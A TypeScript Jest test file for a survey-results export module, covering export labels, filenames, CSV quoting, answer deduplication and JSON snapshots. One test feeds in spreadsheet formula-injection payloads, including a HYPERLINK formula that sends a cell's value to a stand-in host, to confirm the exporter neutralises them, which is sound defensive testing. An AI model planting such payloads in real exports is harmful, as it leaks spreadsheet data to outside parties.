import {
  SURVEY_RESULTS_EXPORT_OPTIONS,
  SURVEY_RESULTS_EXPORT_TYPES,
  buildSurveyResultsExportBaseFileName,
  buildSurveyResultsExportControlsDisplayDescriptor,
  buildSurveyResultsExportDownloadPlan,
  buildSurveyResultsExportGenerationPlan,
  buildSurveyResultsQuestionsCsvExport,
  buildSurveyResultsQuestionsJsonExport,
  buildSurveyResultsResponsesCsvExport,
  buildSurveyResultsResponsesJsonExport,
  getSurveyResultsExportTypeLabel,
  selectCountableResultRows,
} from './surveyResultsExportPlans';
import { buildSurveyResultsFilteredQuestionsForExport } from './surveyResultsExportRows';

describe('surveyResultsExportPlans', () => {
  it('keeps export options in the existing render order', () => {
    expect(SURVEY_RESULTS_EXPORT_OPTIONS).toEqual([
      { value: SURVEY_RESULTS_EXPORT_TYPES.CSV_QUESTIONS, label: 'CSV: Questions' },
      {
        value: SURVEY_RESULTS_EXPORT_TYPES.CSV_QUESTIONS_AND_RESPONSES,
        label: 'CSV: Questions + Responses',
      },
      { value: SURVEY_RESULTS_EXPORT_TYPES.JSON_QUESTIONS, label: 'JSON: Questions' },
      {
        value: SURVEY_RESULTS_EXPORT_TYPES.JSON_QUESTIONS_AND_RESPONSES,
        label: 'JSON: Questions + Responses',
      },
    ]);
  });

  it('formats known and legacy export labels without mutating options', () => {
    const before = JSON.stringify(SURVEY_RESULTS_EXPORT_OPTIONS);

    expect(getSurveyResultsExportTypeLabel('csv-questions')).toBe('CSV: Questions');
    expect(getSurveyResultsExportTypeLabel(' json-questions-and-responses ')).toBe('JSON: Questions + Responses');
    expect(getSurveyResultsExportTypeLabel('Legacy Removed Export')).toBe('Legacy Removed Export');
    expect(getSurveyResultsExportTypeLabel(null)).toBe('');

    expect(JSON.stringify(SURVEY_RESULTS_EXPORT_OPTIONS)).toBe(before);
  });

  it('builds export controls display descriptors from shell state', () => {
    expect(
      buildSurveyResultsExportControlsDisplayDescriptor({
        exportAreaOpen: 1,
        exportType: ' json-questions-and-responses ',
      }),
    ).toEqual({
      exportAreaOpen: true,
      exportOptions: SURVEY_RESULTS_EXPORT_OPTIONS,
      exportTypeLabel: 'JSON: Questions + Responses',
    });

    expect(buildSurveyResultsExportControlsDisplayDescriptor()).toEqual({
      exportAreaOpen: false,
      exportOptions: SURVEY_RESULTS_EXPORT_OPTIONS,
      exportTypeLabel: '',
    });
  });

  it('builds export base filenames from mode and export type descriptors', () => {
    expect(
      buildSurveyResultsExportBaseFileName({
        exportType: SURVEY_RESULTS_EXPORT_TYPES.CSV_QUESTIONS,
        surveyIdShort: 'abc-def',
        viewMode: 'survey',
      }),
    ).toBe('contextEngine_surveyQuestions_abc-def');

    expect(
      buildSurveyResultsExportBaseFileName({
        exportType: SURVEY_RESULTS_EXPORT_TYPES.JSON_QUESTIONS_AND_RESPONSES,
        surveyIdShort: 'abc-def',
        viewMode: 'survey',
      }),
    ).toBe('contextEngine_surveyResults_abc-def');

    expect(
      buildSurveyResultsExportBaseFileName({
        exportType: SURVEY_RESULTS_EXPORT_TYPES.JSON_QUESTIONS,
        viewMode: 'questions',
      }),
    ).toBe('contextEngine_filteredQuestions');

    expect(
      buildSurveyResultsExportBaseFileName({
        exportType: SURVEY_RESULTS_EXPORT_TYPES.CSV_QUESTIONS_AND_RESPONSES,
        viewMode: 'questions',
      }),
    ).toBe('contextEngine_questionResults');

    expect(
      buildSurveyResultsExportBaseFileName({
        exportType: SURVEY_RESULTS_EXPORT_TYPES.CSV_QUESTIONS_AND_RESPONSES,
        surveyIdShort: '',
        viewMode: 'survey',
      }),
    ).toBe('contextEngine_surveyResults_all');
  });

  it('plans export generation without invoking download side effects', () => {
    expect(
      buildSurveyResultsExportGenerationPlan({
        baseFileName: 'contextEngine_surveyResults_alpha',
        exportType: SURVEY_RESULTS_EXPORT_TYPES.CSV_QUESTIONS_AND_RESPONSES,
        timestamp: '2026_05_28T10_00_00_000Z',
      }),
    ).toEqual({
      alertMessage: '',
      filename: 'contextEngine_surveyResults_alpha_2026_05_28T10_00_00_000Z.csv',
      generatorKey: 'questions-responses-csv',
      isCsv: true,
      mimeType: 'text/csv;charset=utf-8;',
      status: 'ready',
    });

    expect(
      buildSurveyResultsExportGenerationPlan({
        baseFileName: 'contextEngine_filteredQuestions',
        exportType: SURVEY_RESULTS_EXPORT_TYPES.JSON_QUESTIONS,
        timestamp: '2026_05_28T10_00_00_000Z',
      }),
    ).toEqual({
      alertMessage: '',
      filename: 'contextEngine_filteredQuestions_2026_05_28T10_00_00_000Z.json',
      generatorKey: 'questions-json',
      isCsv: false,
      mimeType: 'application/json;charset=utf-8;',
      status: 'ready',
    });

    expect(
      buildSurveyResultsExportGenerationPlan({
        exportType: ' csv-questions ',
      }),
    ).toEqual({
      alertMessage: 'Invalid export type selected.',
      filename: '',
      generatorKey: null,
      isCsv: false,
      mimeType: '',
      status: 'invalid',
    });
  });

  it('plans export download inert states before Blob creation', () => {
    const csvGenerationPlan = buildSurveyResultsExportGenerationPlan({
      baseFileName: 'contextEngine_filteredQuestions',
      exportType: SURVEY_RESULTS_EXPORT_TYPES.CSV_QUESTIONS,
      timestamp: '2026_05_28T10_00_00_000Z',
    });

    expect(
      buildSurveyResultsExportDownloadPlan({
        fileContent: '"questionID","prompt"\r\n',
        generationPlan: csvGenerationPlan,
      }).status,
    ).toBe('empty');

    expect(
      buildSurveyResultsExportDownloadPlan({
        fileContent: '"questionID","prompt","type","tags","options"',
        generationPlan: csvGenerationPlan,
      }),
    ).toEqual({
      alertMessage: 'No data available to download for this export type.',
      fileContent: '',
      filename: '',
      mimeType: '',
      status: 'empty',
    });

    expect(
      buildSurveyResultsExportDownloadPlan({
        fileContent: '"questionID","prompt","type","tags","options"\n"q1","Prompt","freeform","",""',
        generationPlan: csvGenerationPlan,
      }),
    ).toEqual({
      alertMessage: '',
      fileContent: '"questionID","prompt","type","tags","options"\n"q1","Prompt","freeform","",""',
      filename: 'contextEngine_filteredQuestions_2026_05_28T10_00_00_000Z.csv',
      mimeType: 'text/csv;charset=utf-8;',
      status: 'download',
    });

    expect(
      buildSurveyResultsExportDownloadPlan({
        fileContent: '   ',
        generationPlan: buildSurveyResultsExportGenerationPlan({
          exportType: SURVEY_RESULTS_EXPORT_TYPES.JSON_QUESTIONS_AND_RESPONSES,
        }),
      }),
    ).toMatchObject({
      alertMessage: 'No data available to download for this export type.',
      status: 'empty',
    });
  });

  it('builds questions-only CSV with stable quoting and JSON option arrays', () => {
    expect(
      buildSurveyResultsQuestionsCsvExport([
        {
          id: 'q1',
          options: ['Alpha', 'Beta'],
          prompt: 'Question "One"',
          tags: ['tag-a', 'tag-b'],
          type: 'multichoice',
        },
      ]),
    ).toBe(
      '"questionID","prompt","type","tags","options","voiceCredits","scale","singleSelect","maxSelections"\n' +
        '"q1","Question ""One""","multichoice","tag-a;tag-b","[""Alpha"",""Beta""]","","","",""',
    );
  });

  it('keeps each question’s answer scale and selection limits', () => {
    const questions = buildSurveyResultsFilteredQuestionsForExport({
      networkQuestions: {
        fives: { type: 'rating', scale: { min: 1, max: 5, minLabel: 'Low', maxLabel: 'High' } },
        tens: { type: 'rating' },
        one: { type: 'multichoice', options: ['A', 'B', 'C'], singleSelect: true },
        three: { type: 'multichoice', options: ['A', 'B', 'C'], maxSelections: 3 },
        open: { type: 'freeform' },
      },
      questionIds: ['fives', 'tens', 'one', 'three', 'open'],
    });
    const [header, ...rows] = buildSurveyResultsQuestionsCsvExport(questions)
      .split('\n')
      .map((line) => Array.from(line.matchAll(/"((?:[^"]|"")*)"(?:,|$)/g), (match) => match[1].replace(/""/g, '"')));
    const column = (name: string) => rows.map((row) => row[header.indexOf(name)]);
    expect(column('scale').map((scale) => scale && JSON.parse(scale))).toEqual([
      { min: 1, max: 5, minLabel: 'Low', maxLabel: 'High', step: 1 },
      { min: 0, max: 10, minLabel: '0', maxLabel: '10', step: 1 },
      '',
      '',
      '',
    ]);
    expect(column('singleSelect')).toEqual(['', '', 'true', 'false', '']);
    expect(column('maxSelections')).toEqual(['', '', '1', '3', '']);
  });

  it('round-trips punctuation inside option names and selected answers', () => {
    const options = ['Alpha; Beta', 'Comma, option', 'A "quote"', 'Line\nbreak'];
    const readCells = (csv: string) =>
      Array.from(csv.matchAll(/"((?:[^"]|"")*)"(?:,|\n|$)/g), (match) => match[1].replace(/""/g, '"'));
    const questionsCsv = buildSurveyResultsQuestionsCsvExport([{ id: 'q1', type: 'multichoice', options }]);
    expect(JSON.parse(readCells(questionsCsv)[13])).toEqual(options);
    for (const individuals of [false, true]) {
      const response = { questionID: 'q1', answer: { value: options } };
      const csv = buildSurveyResultsResponsesCsvExport({
        networkQuestions: { q1: { type: 'multichoice', options } },
        ...(individuals
          ? {
              viewMode: 'survey',
              surveyViewMode: 'individuals',
              filteredResponses: [{ responder: '0x111', response: { responses: [response] } }],
            }
          : { aggregatorQuestionResponses: { q1: [{ responder: '0x111', response }] } }),
      });
      const cells = readCells(csv);
      expect(JSON.parse(cells[individuals ? 4 : 3])).toEqual(options);
      expect(JSON.parse(cells[6])).toEqual(options);
    }
  });

  it('uses the displayed question bucket even when the payload names another question', () => {
    const csv = buildSurveyResultsResponsesCsvExport({
      networkQuestions: { asked: { prompt: 'Asked here', type: 'binary' }, other: { prompt: 'Different question' } },
      aggregatorQuestionResponses: {
        asked: [{ responder: { walletAddress: '0xa' }, response: { questionID: 'other', answer: { value: 'Agree' } } }],
        other: [{ responder: '0xa', response: { questionID: 'other', answer: { value: 'Disagree' } } }],
      },
    });
    expect(csv.split('\n')).toHaveLength(3);
    expect(csv).toContain('"asked","Asked here","binary","","0xa"');
    expect(csv).toContain('"Disagree"');
  });

  it.each([true, false])(
    'keeps the latest withdrawal when the original answer timestamp stayed behind (individual=%s)',
    (individual) => {
      const old = { questionID: 'q1', answer: { value: 'Old text' }, timestamp: 100 };
      const edit = { questionID: 'q1', answer: { value: '' }, additional: { value: 'Still useful' }, timestamp: 90 };
      const csv = buildSurveyResultsResponsesCsvExport(
        individual
          ? {
              viewMode: 'survey',
              surveyViewMode: 'individuals',
              filteredResponses: [{ responder: '0xa', response: { timestamp: 300, responses: [old, edit] } }],
            }
          : {
              aggregatorQuestionResponses: {
                q1: [
                  { responder: '0xA', response: old, timestamp: 200 },
                  { responder: '0xa', response: edit, timestamp: 300 },
                ],
              },
            },
      );
      expect(csv).not.toContain('Old text');
      expect(csv).toContain('Still useful');
      expect(csv.split('\n')).toHaveLength(2);
    },
  );

  // The page and the HTML report leave out an answer its author cleared, so the data exports do too.
  it.each([true, false])('gives a cleared answer no row, nor the answer it cleared (individual=%s)', (individual) => {
    const old = { questionID: 'q1', answer: { value: 'Old text' }, timestamp: 100 };
    const cleared = { questionID: 'q1', answer: { value: '' }, timestamp: 200 };
    const kept = { questionID: 'q1', answer: { value: 'Kept text' }, timestamp: 100 };
    const csv = buildSurveyResultsResponsesCsvExport(
      individual
        ? {
            viewMode: 'survey',
            surveyViewMode: 'individuals',
            filteredResponses: [
              { responder: '0xa', response: { timestamp: 300, responses: [old, cleared] } },
              { responder: '0xb', response: { timestamp: 300, responses: [kept] } },
            ],
          }
        : {
            aggregatorQuestionResponses: {
              q1: [
                { responder: '0xa', response: old },
                { responder: '0xA', response: cleared },
                { responder: '0xb', response: kept },
              ],
            },
          },
    );
    expect(csv.split('\n')).toHaveLength(2);
    expect(csv).toContain('Kept text');
    expect(csv).not.toContain('Old text');
    expect(csv).not.toContain('0xa');
    // With every answer cleared there is nothing to export, not a header alone.
    expect(
      buildSurveyResultsResponsesCsvExport({
        aggregatorQuestionResponses: { q1: [{ responder: '0xa', response: cleared }] },
      }),
    ).toBe('');
  });

  it('selects for the JSON export the rows the page counts, left as they were stored', () => {
    const stored = (responder: string, value: unknown, timestamp: number, extra = {}) => ({
      responder,
      response: JSON.stringify({ questionID: 'q1', answer: { value }, timestamp, ...extra }),
    });
    const rows = [
      stored('0xa', 'Old text', 100),
      stored('0xA', '', 200),
      stored('0xb', 'Kept text', 100),
      stored('0xc', '', 100, { additional: { value: 'Only a comment' } }),
      stored('0xd', [0, 0], 100),
    ];
    const selected = selectCountableResultRows(
      { q1: rows, q2: [stored('0xa', [0, 0], 100)], q3: [] },
      { q2: { type: 'quadratic', options: ['A', 'B'] } },
      (response) => JSON.parse(String(response)),
    );
    // A cleared allocation is no answer where the question is known to be quadratic.
    expect(selected).toEqual({ q1: [rows[2], rows[3], rows[4]], q2: [], q3: [] });
    expect((selected.q1 as unknown[])[0]).toBe(rows[2]);
  });

  it('keeps exporting the remaining answers when a stored timestamp is outside the date range', () => {
    const csv = buildSurveyResultsResponsesCsvExport({
      aggregatorQuestionResponses: {
        q: [
          { responder: 'first', response: { timestamp: 1e20, answer: { value: 'Missing date' } } },
          { responder: 'second', response: { timestamp: '1700000000.25', answer: { value: 'Known date' } } },
        ],
      },
    });
    expect(csv).toContain('Missing date');
    expect(csv).toContain('Known date');
    expect(csv).toContain('2023-11-14T22:13:20.250Z');
  });

  it('builds survey-individual response CSV with latest-row dedupe', () => {
    const csv = buildSurveyResultsResponsesCsvExport({
      filteredResponses: [
        {
          responder: '0x111',
          response: {
            responses: [
              {
                additional: { encrypted: false, hash: 'old-add-hash', value: 'Old note' },
                answer: { encrypted: false, hash: 'old-hash', value: ['Beta'] },
                conviction: 2,
                questionID: 'q1',
                timeStamp: '2024-12-31T00:00:00.000Z',
              },
              {
                additional: { encrypted: false, hash: 'add-hash-1', value: 'Latest note' },
                answer: { encrypted: false, hash: 'hash-1', value: ['Alpha', 'Gamma'] },
                conviction: 7,
                questionID: 'q1',
                timeStamp: '2025-01-01T00:00:00.000Z',
              },
            ],
          },
        },
        {
          responder: '0x222',
          response: {
            responses: [
              {
                additional: { encrypted: false, value: '' },
                answer: { encrypted: true, value: '*' },
                importance: 4,
                questionId: 'q2',
                timeStamp: '2025-02-02T00:00:00.000Z',
              },
            ],
          },
        },
      ],
      networkQuestions: {
        q1: { options: ['Alpha', 'Beta', 'Gamma'], prompt: 'Question One', type: 'multichoice' },
        q2: { prompt: 'Question Two', type: 'freeform' },
      },
      surveyViewMode: 'individuals',
      viewMode: 'survey',
    });

    const lines = csv.split('\n');
    expect(lines[0]).toBe(
      'responderAddress,questionID,questionPrompt,type,options,importance,answer,answerHash,additionalComments,answerEncrypted,additionalEncrypted,additionalHash,timestamp,voiceCredits,conviction',
    );
    expect(lines[1]).toBe(
      '"0x111","q1","Question One","multichoice","[""Alpha"",""Beta"",""Gamma""]","7","[""Alpha"",""Gamma""]","hash-1","Latest note","false","false","add-hash-1","2025-01-01T00:00:00.000Z","","7"',
    );
    expect(lines[2]).toBe(
      '"0x222","q2","Question Two","freeform","","4","*","","","true","false","","2025-02-02T00:00:00.000Z","",""',
    );
    expect(csv).not.toContain('Old note');
    expect(csv).not.toContain('old-hash');
  });

  it('builds aggregate response CSV from mixed object and string payloads', () => {
    const csv = buildSurveyResultsResponsesCsvExport({
      aggregatorQuestionResponses: {
        q1: [
          {
            responder: '0x111',
            response: JSON.stringify({
              additional: { encrypted: false, hash: 'add-hash', value: 'Current note' },
              answer: { encrypted: false, hash: 'ans-hash', value: ['Alpha', 'Gamma'] },
              conviction: 9,
              questionID: 'q1',
              timeStamp: '2025-03-01T00:00:00.000Z',
            }),
          },
          {
            responder: { address: '0x222' },
            response: {
              additional: { encrypted: false, hash: 'second-add-hash', value: 'Second note' },
              answer: { encrypted: false, hash: 'second-ans-hash', value: ['Beta'] },
              importance: 5,
              timeStamp: '2025-03-02T00:00:00.000Z',
            },
          },
        ],
      },
      networkQuestions: {
        q1: { options: ['Alpha', 'Beta', 'Gamma'], prompt: 'Aggregate Question', type: 'multichoice' },
      },
    });

    const lines = csv.split('\n');
    expect(lines[0]).toBe(
      'questionID,questionPrompt,type,options,responderAddress,importance,answer,answerHash,additionalComments,answerEncrypted,additionalEncrypted,additionalHash,timestamp,voiceCredits,conviction',
    );
    expect(lines[1]).toBe(
      '"q1","Aggregate Question","multichoice","[""Alpha"",""Beta"",""Gamma""]","0x111","9","[""Alpha"",""Gamma""]","ans-hash","Current note","false","false","add-hash","2025-03-01T00:00:00.000Z","","9"',
    );
    expect(lines[2]).toBe(
      '"q1","Aggregate Question","multichoice","[""Alpha"",""Beta"",""Gamma""]","0x222","5","[""Beta""]","second-ans-hash","Second note","false","false","second-add-hash","2025-03-02T00:00:00.000Z","",""',
    );
  });

  it('reads importance before conviction and keeps conviction in its own column', () => {
    const csv = buildSurveyResultsResponsesCsvExport({
      aggregatorQuestionResponses: {
        q1: [
          {
            responder: '0x111',
            response: {
              answer: { encrypted: false, value: 4 },
              conviction: 2,
              importance: 7,
              questionID: 'q1',
              timeStamp: '2025-04-01T00:00:00.000Z',
            },
          },
        ],
      },
      networkQuestions: { q1: { prompt: 'Rated', type: 'rating' } },
    });

    const [header, row] = csv.split('\n');
    const columns = header.split(',');
    const cells = row.split(',');
    expect(cells[columns.indexOf('importance')]).toBe('"7"');
    expect(cells[columns.indexOf('conviction')]).toBe('"2"');
  });

  it('prefers question metadata over the prompt and type a participant payload claims', () => {
    const csv = buildSurveyResultsResponsesCsvExport({
      aggregatorQuestionResponses: {
        q1: [
          {
            responder: '0x1111111111111111111111111111111111111111',
            response: { questionID: 'q1', prompt: 'Spoofed headline', type: 'freeform', answer: { value: 'Agree' } },
          },
        ],
      },
      networkQuestions: { q1: { prompt: 'Canonical prompt', type: 'binary' } },
    });
    expect(csv.split('\n')[1]).toMatch(/^"q1","Canonical prompt","binary",/);
  });

  it('keeps formula-like participant text from running in spreadsheets', () => {
    const csv = buildSurveyResultsResponsesCsvExport({
      aggregatorQuestionResponses: {
        q1: [
          {
            responder: '0x1111111111111111111111111111111111111111',
            response: {
              questionID: 'q1',
              answer: { value: '=HYPERLINK("https://example.test/?d="&A2,"Open")', encrypted: false },
              additional: { value: '+SUM(1,1)', encrypted: false },
            },
          },
          {
            responder: '0x2222222222222222222222222222222222222222',
            response: {
              questionID: 'q1',
              answer: { value: '-3', encrypted: false },
              additional: { value: '@cmd\t-1', encrypted: false },
            },
          },
        ],
      },
      networkQuestions: { q1: { prompt: 'Prompt', type: 'freeform' } },
    });
    const [header, first, second] = csv.split('\n');
    const columns = header.split(',');
    const cell = (line: string, name: string) => line.split('","')[columns.indexOf(name)].replace(/^"|"$/g, '');
    expect(cell(first, 'answer')).toBe(`'=HYPERLINK(""https://example.test/?d=""&A2,""Open"")`);
    expect(cell(first, 'additionalComments')).toBe("'+SUM(1,1)");
    expect(cell(second, 'answer')).toBe('-3');
    expect(cell(second, 'additionalComments')).toBe("'@cmd\t-1");

    const questionsCsv = buildSurveyResultsQuestionsCsvExport([{ id: 'q1', prompt: '\t=1+1', type: 'freeform' }]);
    expect(questionsCsv.split('\n')[1]).toBe(`"q1","'\t=1+1","freeform","","","","","",""`);
  });

  it('builds questions JSON from an explicit export snapshot', () => {
    expect(
      buildSurveyResultsQuestionsJsonExport({
        counts: {
          filteredQuestions: 1,
          filteredResponses: 2,
          totalQuestions: 3,
          totalResponses: 4,
        },
        exportedAt: '2026-07-06T00:00:00.000Z',
        filteredQuestions: [{ id: 'q1' }],
        filterState: { search: 'alpha' },
        sessionSlug: 'demo-session',
        surveyId: 'survey-1',
        surveyTitle: 'Demo Survey',
        surveyViewMode: 'aggregate',
        viewMode: 'survey',
      }),
    ).toBe(
      JSON.stringify(
        {
          exportedAt: '2026-07-06T00:00:00.000Z',
          sessionSlug: 'demo-session',
          viewMode: 'survey',
          surveyViewMode: 'aggregate',
          surveyId: 'survey-1',
          surveyTitle: 'Demo Survey',
          counts: {
            totalQuestions: 3,
            filteredQuestions: 1,
            totalResponses: 4,
            filteredResponses: 2,
          },
          filterState: { search: 'alpha' },
          filteredQuestions: [{ id: 'q1' }],
        },
        null,
        2,
      ),
    );
  });

  it('builds responses JSON with filtered response payload branches', () => {
    expect(
      buildSurveyResultsResponsesJsonExport({
        counts: {
          filteredQuestions: 1,
          filteredResponses: 2,
          totalQuestions: 3,
          totalResponses: 4,
        },
        exportedAt: '2026-07-06T00:00:00.000Z',
        filteredQuestionResponses: { q1: [{ response: 'alpha' }] },
        filteredQuestions: [{ id: 'q1' }],
        filteredResponses: [{ responder: '0xabc' }],
        filterState: { search: 'alpha' },
        sessionSlug: 'demo-session',
        surveyId: 'survey-1',
        surveyTitle: 'Demo Survey',
        surveyViewMode: 'aggregate',
        viewMode: 'survey',
      }),
    ).toBe(
      JSON.stringify(
        {
          exportedAt: '2026-07-06T00:00:00.000Z',
          sessionSlug: 'demo-session',
          viewMode: 'survey',
          surveyViewMode: 'aggregate',
          surveyId: 'survey-1',
          surveyTitle: 'Demo Survey',
          counts: {
            totalQuestions: 3,
            filteredQuestions: 1,
            totalResponses: 4,
            filteredResponses: 2,
          },
          filterState: { search: 'alpha' },
          filteredQuestions: [{ id: 'q1' }],
          filteredQuestionResponses: { q1: [{ response: 'alpha' }] },
          filteredResponses: [{ responder: '0xabc' }],
        },
        null,
        2,
      ),
    );
  });
});
